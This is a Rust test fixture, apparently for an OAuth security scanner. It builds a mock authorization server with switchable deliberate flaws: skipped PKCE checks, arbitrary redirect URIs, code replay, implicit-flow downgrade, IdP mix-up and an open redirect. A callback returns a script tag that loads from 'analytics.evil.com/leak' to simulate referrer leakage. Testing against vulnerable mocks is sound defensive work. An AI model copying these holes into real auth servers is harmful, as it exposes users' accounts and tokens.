use serde::{Deserialize, Serialize};
use serde_json::json;
use std::collections::HashMap;
use std::sync::{Arc, Mutex};
use wiremock::{
    matchers::{method, path},
    Mock, MockServer, Request, ResponseTemplate,
};

#[derive(Debug, Clone, PartialEq)]
pub enum ServerType {
    SecureServer,
    NoPkceValidation,
    AcceptsAnyRedirectUri,
    NoStateValidation,
    AllowsCodeReplay,
    AcceptsImplicitDowngrade,
    CrossIdpMixUp,
    OpenRedirectVulnerable,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AuthState {
    pub client_id: String,
    pub redirect_uri: String,
    pub response_type: String,
    pub scope: String,
    pub state: Option<String>,
    pub code_challenge: Option<String>,
    pub code_challenge_method: Option<String>,
    pub code: String,
    pub used: bool,
}

pub struct MockOauthServer {
    pub server: MockServer,
    pub server_type: ServerType,
    pub issued_codes: Arc<Mutex<HashMap<String, AuthState>>>,
    pub valid_client_id: String,
    pub valid_redirect_uris: Vec<String>,
}

impl MockOauthServer {
    pub async fn new(server_type: ServerType) -> Self {
        let server = MockServer::start().await;
        let issued_codes = Arc::new(Mutex::new(HashMap::new()));

        let valid_client_id = "test-client".to_string();
        let valid_redirect_uris = vec![
            "https://app.example.com/callback".to_string(),
        ];

        let mock = Self {
            server,
            server_type,
            issued_codes,
            valid_client_id,
            valid_redirect_uris,
        };

        mock.setup_handlers().await;
        mock
    }

    pub fn authorization_endpoint(&self) -> String {
        format!("{}/oauth/authorize", self.server.uri())
    }

    pub fn token_endpoint(&self) -> String {
        format!("{}/oauth/token", self.server.uri())
    }

    async fn setup_handlers(&self) {
        let state = Arc::clone(&self.issued_codes);
        let server_type = self.server_type.clone();
        let valid_client_id = self.valid_client_id.clone();
        let valid_redirect_uris = self.valid_redirect_uris.clone();

        let server_type_login = self.server_type.clone();
        Mock::given(method("GET"))
            .and(path("/login"))
            .respond_with(move |req: &Request| {
                let url = req.url.clone();
                let params: HashMap<String, String> = url.query_pairs().into_owned().collect();

                if server_type_login == ServerType::OpenRedirectVulnerable {
                    if let Some(next) = params.get("next") {
                        return ResponseTemplate::new(302).insert_header("Location", next.to_string());
                    }
                    if let Some(next) = params.get("returnTo") {
                        return ResponseTemplate::new(302).insert_header("Location", next.to_string());
                    }
                    if let Some(next) = params.get("redirect") {
                        return ResponseTemplate::new(302).insert_header("Location", next.to_string());
                    }
                }

                ResponseTemplate::new(200).set_body_string("Login Page")
            })
            .mount(&self.server)
            .await;

        Mock::given(method("GET"))
            .and(path("/oauth/authorize"))
            .respond_with(move |req: &Request| {
                let url = req.url.clone();
                let params: HashMap<String, String> = url.query_pairs().into_owned().collect();

                let client_id = params.get("client_id").cloned().unwrap_or_default();
                let redirect_uri = params.get("redirect_uri").cloned().unwrap_or_default();
                let response_type = params.get("response_type").cloned().unwrap_or_default();
                let state_param = params.get("state").cloned();
                let code_challenge = params.get("code_challenge").cloned();
                let code_challenge_method = params.get("code_challenge_method").cloned();

                if client_id != valid_client_id {
                    return ResponseTemplate::new(400).set_body_json(json!({"error": "invalid_client"}));
                }

                if server_type != ServerType::AcceptsAnyRedirectUri && !valid_redirect_uris.contains(&redirect_uri) {
                     return ResponseTemplate::new(400).set_body_json(json!({"error": "invalid_redirect_uri"}));
                }

                if response_type == "token" && server_type == ServerType::AcceptsImplicitDowngrade {
                     let mut redirect_url = url::Url::parse(&redirect_uri).unwrap();
                     let mut fragment = String::new();
                     fragment.push_str("access_token=implicit_token&token_type=bearer&expires_in=3600");
                     if let Some(s) = &state_param {
                         fragment.push_str(&format!("&state={}", s));
                     }
                     redirect_url.set_fragment(Some(&fragment));
                     return ResponseTemplate::new(302).insert_header("Location", redirect_url.to_string());
                } else if response_type != "code" {
                    return ResponseTemplate::new(400).set_body_json(json!({"error": "unsupported_response_type"}));
                }

                let code = format!("code_{}", uuid::Uuid::new_v4().to_string().replace("-", ""));

                let auth_state = AuthState {
                    client_id,
                    redirect_uri: redirect_uri.clone(),
                    response_type,
                    scope: params.get("scope").cloned().unwrap_or_default(),
                    state: state_param.clone(),
                    code_challenge,
                    code_challenge_method,
                    code: code.clone(),
                    used: false,
                };

                state.lock().unwrap().insert(code.clone(), auth_state);

                let mut redirect_url = url::Url::parse(&redirect_uri).unwrap();
                let mut query = format!("code={}", code);
                if let Some(s) = state_param {
                    query.push_str(&format!("&state={}", s));
                }
                redirect_url.set_query(Some(&query));

                ResponseTemplate::new(302).insert_header("Location", redirect_url.to_string())
            })
            .mount(&self.server)
            .await;

        let server_type_cb = self.server_type.clone();

        Mock::given(method("GET"))
            .and(path("/callback"))
            .respond_with(move |req: &Request| {
                let url = req.url.clone();
                let params: HashMap<String, String> = url.query_pairs().into_owned().collect();

                if let Some(code) = params.get("code") {
                    if server_type_cb == ServerType::CrossIdpMixUp && code == "foreign_idp_code_12345" {
                        // The test driver will capture this redirect to verify vulnerability
                        return ResponseTemplate::new(302).insert_header("Location", "/mixup-vuln");
                    }
                }

                // For referrer leakage mock:
                // Return a page that triggers a cross-origin request
                if url.to_string().contains("vulnerable-callback") {
                    return ResponseTemplate::new(200).set_body_string("<html><script src='http://analytics.evil.com/leak'></script></html>");
                }

                ResponseTemplate::new(200).set_body_string("Callback Processed")
            })
            .mount(&self.server)
            .await;

        let state2 = Arc::clone(&self.issued_codes);
        let server_type2 = self.server_type.clone();

        Mock::given(method("POST"))
            .and(path("/oauth/token"))
            .respond_with(move |req: &Request| {
                let body: HashMap<String, String> = serde_urlencoded::from_bytes(&req.body).unwrap_or_default();

                let grant_type = body.get("grant_type").cloned().unwrap_or_default();
                if grant_type != "authorization_code" {
                    return ResponseTemplate::new(400).set_body_json(json!({"error": "unsupported_grant_type"}));
                }

                let code = body.get("code").cloned().unwrap_or_default();
                let code_verifier = body.get("code_verifier").cloned();

                let mut state_map = state2.lock().unwrap();

                if let Some(auth_state) = state_map.get_mut(&code) {
                    if auth_state.used && server_type2 != ServerType::AllowsCodeReplay {
                        return ResponseTemplate::new(400).set_body_json(json!({"error": "invalid_grant", "error_description": "Code already used"}));
                    }

                    if server_type2 != ServerType::NoPkceValidation && server_type2 != ServerType::AllowsCodeReplay {
                        if auth_state.code_challenge.is_some() {
                             if let Some(verifier) = code_verifier {
                                let challenge = auth_state.code_challenge.as_ref().unwrap();
                                let method = auth_state.code_challenge_method.as_deref().unwrap_or("plain");

                                if method == "S256" {
                                    use sha2::Digest;
                                    use base64::{engine::general_purpose::URL_SAFE_NO_PAD, Engine as _};
                                    let mut hasher = sha2::Sha256::new();
                                    sha2::Digest::update(&mut hasher, verifier.as_bytes());
                                    let result = sha2::Digest::finalize(hasher);
                                    let calculated_challenge = URL_SAFE_NO_PAD.encode(result);

                                    if calculated_challenge != *challenge {
                                         return ResponseTemplate::new(400).set_body_json(json!({"error": "invalid_grant", "error_description": "Code verifier mismatch"}));
                                    }
                                } else if method == "plain" {
                                    if verifier != *challenge {
                                         return ResponseTemplate::new(400).set_body_json(json!({"error": "invalid_grant", "error_description": "Code verifier mismatch"}));
                                    }
                                }
                             } else {
                                  return ResponseTemplate::new(400).set_body_json(json!({"error": "invalid_grant", "error_description": "Code verifier required"}));
                             }
                        } else {
                             return ResponseTemplate::new(400).set_body_json(json!({"error": "invalid_request", "error_description": "PKCE required"}));
                        }
                    }

                    auth_state.used = true;

                    ResponseTemplate::new(200).set_body_json(json!({
                        "access_token": format!("at_{}", uuid::Uuid::new_v4().to_string().replace("-", "")),
                        "token_type": "Bearer",
                        "expires_in": 3600,
                        "refresh_token": format!("rt_{}", uuid::Uuid::new_v4().to_string().replace("-", ""))
                    }))
                } else {
                    ResponseTemplate::new(400).set_body_json(json!({"error": "invalid_grant", "error_description": "Invalid code"}))
                }
            })
            .mount(&self.server)
            .await;
    }
}